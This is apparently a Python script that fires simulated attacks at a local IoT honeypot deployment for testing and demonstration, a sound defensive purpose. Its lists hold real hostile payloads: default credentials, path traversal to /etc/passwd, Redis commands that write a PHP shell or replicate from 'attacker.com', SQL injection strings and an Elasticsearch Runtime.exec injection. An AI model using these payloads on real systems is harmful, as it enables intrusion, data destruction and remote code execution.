#!/usr/bin/env python3
"""
Attack Simulation Script for IoT Honeypot Network
Simulates various attack patterns against deployed honeypots for testing and demonstration.
"""
import asyncio
import argparse
import random
import httpx
from typing import List, Dict, Any
from datetime import datetime

# Common credentials used in IoT attacks
COMMON_CREDENTIALS = [
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "12345"),
    ("admin", ""),
    ("root", "root"),
    ("root", "toor"),
    ("root", "password"),
    ("user", "user"),
    ("guest", "guest"),
    ("admin", "admin123"),
    ("support", "support"),
    ("ubnt", "ubnt"),
    ("pi", "raspberry"),
    ("default", "default"),
]

# Malicious paths to probe (HTTP Camera)
SUSPICIOUS_PATHS = [
    "/admin",
    "/cgi-bin/config.cgi",
    "/.env",
    "/config/config.json",
    "/wp-admin",
    "/phpmyadmin",
    "/shell.php",
    "/cmd",
    "/HNAP1",
    "/sdk",
    "/onvif/device_service",
    "/setup.cgi",
    "/login.cgi",
    "/../../../etc/passwd",
]

# Router admin paths
ROUTER_PATHS = [
    "/admin",
    "/login.html",
    "/cgi-bin/luci",
    "/HNAP1/",
    "/goform/login",
    "/userRpm/LoginRpm.htm",
    "/management.html",
    "/system.html",
    "/wlsecurity.html",
    "/firmware.html",
    "/backup.html",
    "/password.html",
]

# MySQL credentials commonly tried
MYSQL_CREDENTIALS = [
    ("root", ""),
    ("root", "root"),
    ("root", "mysql"),
    ("root", "password"),
    ("root", "123456"),
    ("mysql", "mysql"),
    ("admin", "admin"),
    ("test", "test"),
    ("debian-sys-maint", ""),
]

# Redis commands used in attacks
REDIS_COMMANDS = [
    "INFO",
    "CONFIG GET *",
    "KEYS *",
    "CLIENT LIST",
    "DEBUG SEGFAULT",
    "FLUSHALL",
    "CONFIG SET dir /var/www/html",
    "CONFIG SET dbfilename shell.php",
    "SLAVEOF attacker.com 6379",
    "MODULE LOAD /tmp/exp.so",
]

# Elasticsearch attack payloads
ELASTICSEARCH_PATHS = [
    "/_cat/indices",
    "/_search",
    "/_cluster/health",
    "/_nodes",
    "/_all/_search",
    "/_plugin/head/",
    "/_river/_search",
    "/.kibana/index-pattern/_search",
    "/_snapshot",
    "/_cat/master",
]

ELASTICSEARCH_QUERIES = [
    {"query": {"match_all": {}}},
    {"script_fields": {"test": {"script": "java.lang.Runtime.getRuntime().exec('id')"}}},
    {"query": {"wildcard": {"_all": "*"}}},
]

# Fake source IPs (for demonstration)
FAKE_SOURCE_IPS = [
    "185.220.101.{}",   # Tor exit nodes range
    "45.227.253.{}",    # Known scanner
    "193.32.162.{}",    # European scanner
    "123.45.67.{}",     # Asian range
    "103.152.118.{}",   # VPN provider
]


class AttackSimulator:
    """Simulates various attacks against honeypots."""
    
    def __init__(self, target_host: str = "localhost", api_url: str = "http://localhost:8000"):
        self.target_host = target_host
        self.api_url = api_url
        self.attacks_sent = 0
        
    def _random_ip(self) -> str:
        """Generate a random fake source IP."""
        template = random.choice(FAKE_SOURCE_IPS)
        return template.format(random.randint(1, 254))
    
    async def get_running_honeypots(self) -> List[Dict[str, Any]]:
        """Get list of running honeypots from API."""
        async with httpx.AsyncClient(timeout=10.0) as client:
            response = await client.get(f"{self.api_url}/api/honeypots")
            data = response.json()
            return [h for h in data.get("honeypots", []) if h["status"] == "running"]
    
    async def simulate_brute_force(self, port: int, protocol: str = "http", count: int = 5):
        """Simulate brute force login attempts."""
        print(f"\n🔐 Simulating brute force attack on port {port} ({protocol})...")
        
        for i in range(count):
            creds = random.choice(COMMON_CREDENTIALS)
            source_ip = self._random_ip()
            
            if protocol == "http":
                await self._http_login_attempt(port, creds[0], creds[1], source_ip)
            else:
                await self._log_attack_direct(port, source_ip, "brute_force", protocol, creds)
            
            self.attacks_sent += 1
            print(f"  [{i+1}/{count}] Login attempt: {creds[0]}:{creds[1]} from {source_ip}")
            await asyncio.sleep(random.uniform(0.3, 1.0))
    
    async def simulate_path_scan(self, port: int, count: int = 5):
        """Simulate path scanning/probing."""
        print(f"\n🔍 Simulating path scan on port {port}...")
        
        paths = random.sample(SUSPICIOUS_PATHS, min(count, len(SUSPICIOUS_PATHS)))
        for i, path in enumerate(paths):
            source_ip = self._random_ip()
            await self._http_request(port, path, source_ip)
            self.attacks_sent += 1
            print(f"  [{i+1}/{len(paths)}] Probing: {path} from {source_ip}")
            await asyncio.sleep(random.uniform(0.2, 0.8))
    
    async def _http_login_attempt(self, port: int, username: str, password: str, source_ip: str):
        """Attempt HTTP login on camera honeypot."""
        try:
            async with httpx.AsyncClient(timeout=5.0) as client:
                response = await client.post(
                    f"http://{self.target_host}:{port}/login",
                    data={"username": username, "password": password},
                    headers={"X-Forwarded-For": source_ip},
                    follow_redirects=False
                )
        except Exception as e:
            print(f"    ⚠️  Connection error: {e}")
    
    async def _http_request(self, port: int, path: str, source_ip: str):
        """Make HTTP request to probe paths."""
        try:
            async with httpx.AsyncClient(timeout=5.0) as client:
                await client.get(
                    f"http://{self.target_host}:{port}{path}",
                    headers={"X-Forwarded-For": source_ip}
                )
        except:
            pass
    
    async def _log_attack_direct(self, port: int, source_ip: str, attack_type: str,
                                  protocol: str, credentials: tuple = None, command: str = None, payload: str = None):
        """Log attack directly via API (for non-HTTP honeypots)."""
        try:
            data = {
                "honeypot_port": port,
                "source_ip": source_ip,
                "source_port": random.randint(30000, 65000),
                "attack_type": attack_type,
                "protocol": protocol,
            }
            if credentials:
                data["credentials"] = {"username": credentials[0], "password": credentials[1]}
            if command:
                data["command"] = command
            if payload:
                data["payload"] = payload

            async with httpx.AsyncClient(timeout=5.0) as client:
                await client.post(f"{self.api_url}/api/attacks/log", json=data)
        except Exception as e:
            print(f"    ⚠️  API error: {e}")

    async def simulate_mysql_attacks(self, port: int, count: int = 5):
        """Simulate MySQL brute force and query injection attacks."""
        print(f"\n🗄️  Simulating MySQL attacks on port {port}...")
        
        # Brute force attempts
        for i in range(count):
            creds = random.choice(MYSQL_CREDENTIALS)
            source_ip = self._random_ip()
            await self._log_attack_direct(port, source_ip, "brute_force", "mysql", creds)
            self.attacks_sent += 1
            print(f"  [{i+1}/{count}] MySQL login: {creds[0]}:{creds[1]} from {source_ip}")
            await asyncio.sleep(random.uniform(0.3, 0.8))
        
        # SQL injection attempts
        sql_injections = [
            "SELECT * FROM users; DROP TABLE users;--",
            "' OR '1'='1",
            "UNION SELECT username, password FROM mysql.user",
            "SELECT LOAD_FILE('/etc/passwd')",
            "SELECT * INTO OUTFILE '/var/www/shell.php'",
        ]
        inject_count = max(2, count // 3)
        for i in range(inject_count):
            source_ip = self._random_ip()
            query = random.choice(sql_injections)
            await self._log_attack_direct(port, source_ip, "sql_injection", "mysql", command=query)
            self.attacks_sent += 1
            print(f"  [SQL Injection] {query[:40]}... from {source_ip}")
            await asyncio.sleep(random.uniform(0.2, 0.5))

    async def simulate_redis_attacks(self, port: int, count: int = 5):
        """Simulate Redis unauthorized access and command execution."""
        print(f"\n📮 Simulating Redis attacks on port {port}...")
        
        # Unauthorized command execution
        commands_to_try = random.sample(REDIS_COMMANDS, min(count, len(REDIS_COMMANDS)))
        for i, cmd in enumerate(commands_to_try):
            source_ip = self._random_ip()
            attack_type = "unauthorized_access" if i == 0 else "command_execution"
            await self._log_attack_direct(port, source_ip, attack_type, "redis", command=cmd)
            self.attacks_sent += 1
            print(f"  [{i+1}/{len(commands_to_try)}] Redis command: {cmd[:30]}... from {source_ip}")
            await asyncio.sleep(random.uniform(0.2, 0.6))
        
        # Replication attack simulation
        source_ip = self._random_ip()
        await self._log_attack_direct(port, source_ip, "replication_attack", "redis", 
                                      command="SLAVEOF attacker.com 6379")
        self.attacks_sent += 1
        print(f"  [Replication Attack] SLAVEOF command from {source_ip}")

    async def simulate_elasticsearch_attacks(self, port: int, count: int = 5):
        """Simulate Elasticsearch enumeration and RCE attempts."""
        print(f"\n🔎 Simulating Elasticsearch attacks on port {port}...")
        
        # Path enumeration
        paths_to_try = random.sample(ELASTICSEARCH_PATHS, min(count, len(ELASTICSEARCH_PATHS)))
        for i, path in enumerate(paths_to_try):
            source_ip = self._random_ip()
            try:
                async with httpx.AsyncClient(timeout=5.0) as client:
                    await client.get(
                        f"http://{self.target_host}:{port}{path}",
                        headers={"X-Forwarded-For": source_ip}
                    )
            except:
                pass
            self.attacks_sent += 1
            print(f"  [{i+1}/{len(paths_to_try)}] ES enumeration: {path} from {source_ip}")
            await asyncio.sleep(random.uniform(0.2, 0.5))
        
        # RCE attempts via script injection
        for i in range(min(3, count // 2)):
            source_ip = self._random_ip()
            query = random.choice(ELASTICSEARCH_QUERIES)
            await self._log_attack_direct(port, source_ip, "rce_attempt", "elasticsearch", 
                                          payload=str(query))
            self.attacks_sent += 1
            print(f"  [RCE Attempt] Script injection from {source_ip}")
            await asyncio.sleep(random.uniform(0.3, 0.6))

    async def simulate_router_attacks(self, port: int, count: int = 5):
        """Simulate router admin panel attacks."""
        print(f"\n🌐 Simulating Router Admin attacks on port {port}...")
        
        # Brute force admin login
        router_creds = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "1234"),
            ("admin", ""),
            ("root", "root"),
            ("user", "user"),
            ("cisco", "cisco"),
            ("ubnt", "ubnt"),
        ]
        
        for i in range(count):
            creds = random.choice(router_creds)
            source_ip = self._random_ip()
            try:
                async with httpx.AsyncClient(timeout=5.0) as client:
                    await client.post(
                        f"http://{self.target_host}:{port}/login",
                        data={"username": creds[0], "password": creds[1]},
                        headers={"X-Forwarded-For": source_ip},
                        follow_redirects=False
                    )
            except:
                pass
            self.attacks_sent += 1
            print(f"  [{i+1}/{count}] Router login: {creds[0]}:{creds[1]} from {source_ip}")
            await asyncio.sleep(random.uniform(0.3, 0.8))
        
        # Path scanning for config files
        paths_to_try = random.sample(ROUTER_PATHS, min(count // 2, len(ROUTER_PATHS)))
        for path in paths_to_try:
            source_ip = self._random_ip()
            try:
                async with httpx.AsyncClient(timeout=5.0) as client:
                    await client.get(
                        f"http://{self.target_host}:{port}{path}",
                        headers={"X-Forwarded-For": source_ip}
                    )
            except:
                pass
            self.attacks_sent += 1
            print(f"  [Path Scan] {path} from {source_ip}")
            await asyncio.sleep(random.uniform(0.2, 0.5))

    async def run_full_simulation(self, intensity: str = "medium"):
        """Run a full attack simulation against all running honeypots."""
        print("\n" + "="*60)
        print("🎯 IoT Honeypot Attack Simulator")
        print("="*60)
        print(f"⏰ Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"📊 Intensity: {intensity}")

        # Get running honeypots
        honeypots = await self.get_running_honeypots()

        if not honeypots:
            print("\n❌ No running honeypots found!")
            print("   Deploy and start honeypots first, then run this script.")
            return

        print(f"\n📡 Found {len(honeypots)} running honeypot(s):")
        for hp in honeypots:
            print(f"   • {hp['name']} ({hp['type']}) on port {hp['port']}")

        # Determine attack count based on intensity
        counts = {"low": 3, "medium": 10, "high": 25, "extreme": 50}
        attack_count = counts.get(intensity, 10)

        # Run attacks on each honeypot
        for hp in honeypots:
            port = hp["port"]
            hp_type = hp["type"]

            print(f"\n{'='*60}")
            print(f"🎯 Attacking: {hp['name']} ({hp_type})")
            print("="*60)

            if hp_type == "http_camera":
                await self.simulate_brute_force(port, "http", attack_count)
                await self.simulate_path_scan(port, attack_count // 2)
            elif hp_type in ["ssh", "telnet"]:
                await self.simulate_brute_force(port, hp_type, attack_count)
            elif hp_type == "mysql":
                await self.simulate_mysql_attacks(port, attack_count)
            elif hp_type == "redis":
                await self.simulate_redis_attacks(port, attack_count)
            elif hp_type == "elasticsearch":
                await self.simulate_elasticsearch_attacks(port, attack_count)
            elif hp_type == "http_router":
                await self.simulate_router_attacks(port, attack_count)
            elif hp_type == "mqtt":
                await self.simulate_brute_force(port, "mqtt", attack_count)
            elif hp_type == "ftp":
                await self.simulate_brute_force(port, "ftp", attack_count)
            else:
                await self.simulate_brute_force(port, hp_type, attack_count)

        # Summary
        print("\n" + "="*60)
        print("📊 SIMULATION COMPLETE")
        print("="*60)
        print(f"✅ Total attacks simulated: {self.attacks_sent}")
        print(f"⏰ Finished: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("\n💡 Check your dashboard to see the attacks in real-time!")
        print(f"   Dashboard: http://localhost:3000")
        print(f"   API Docs:  http://localhost:8000/docs")


async def main():
    parser = argparse.ArgumentParser(description="IoT Honeypot Attack Simulator")
    parser.add_argument("--host", default="localhost", help="Target host (default: localhost)")
    parser.add_argument("--api", default="http://localhost:8000", help="API URL")
    parser.add_argument("--intensity", choices=["low", "medium", "high", "extreme"],
                        default="medium", help="Attack intensity (default: medium)")
    parser.add_argument("--port", type=int, help="Target specific port only")
    parser.add_argument("--brute-force", action="store_true", help="Run only brute force attacks")
    parser.add_argument("--path-scan", action="store_true", help="Run only path scanning")

    args = parser.parse_args()

    simulator = AttackSimulator(target_host=args.host, api_url=args.api)

    if args.port:
        # Attack specific port
        if args.brute_force:
            await simulator.simulate_brute_force(args.port, count=10)
        elif args.path_scan:
            await simulator.simulate_path_scan(args.port, count=10)
        else:
            await simulator.simulate_brute_force(args.port, count=5)
            await simulator.simulate_path_scan(args.port, count=5)
        print(f"\n✅ Total attacks: {simulator.attacks_sent}")
    else:
        # Full simulation
        await simulator.run_full_simulation(intensity=args.intensity)


if __name__ == "__main__":
    asyncio.run(main())

